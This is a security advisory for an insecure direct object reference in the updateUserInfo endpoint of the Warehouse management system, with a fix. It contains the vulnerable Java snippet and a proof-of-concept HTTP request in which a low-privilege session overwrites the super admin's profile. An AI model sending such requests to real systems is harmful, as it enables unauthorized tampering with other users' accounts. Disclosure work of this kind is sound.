# Warehouse — IDOR in updateUserInfo (WH-VULN-008)

| Field | Value |
|-------|-------|
| **Vendor** | yeqifu |
| **Product** | Warehouse 仓库管理系统 |
| **Version** | 0.0.1-SNAPSHOT |
| **Type** | Insecure Direct Object Reference |
| **CWE** | CWE-639 |
| **Authentication** | Low — any authenticated user |

## Summary

`updateUserInfo(UserVo userVo)` updates any user record identified by client-supplied `id` without verifying it matches the current session user.

## Vulnerable code

**File:** `UserController.java:318-336`

```java
@RequestMapping("updateUserInfo")
public ResultObj updateUserInfo(UserVo userVo){
    userService.updateById(userVo);
```

No check: `userVo.getId().equals(sessionUser.getId())`

## Proof of Concept

Login as `lisi` (id=4), modify super admin (id=1):

```http
POST /user/updateUserInfo HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=SESSION_LISI
Content-Length: 35
Connection: close

id=1&name=IDOR_POC_TEST&remark=poc
```

**Expected:** `{"code":200,"msg":"修改成功"}`

## Impact

Unauthorized modification of other users' profile data and avatar paths.

## Remediation

Force `userVo.setId(currentSessionUser.getId())` server-side; reject mismatched IDs.

## References

- `POC_VERIFICATION_REPORT.md` §8
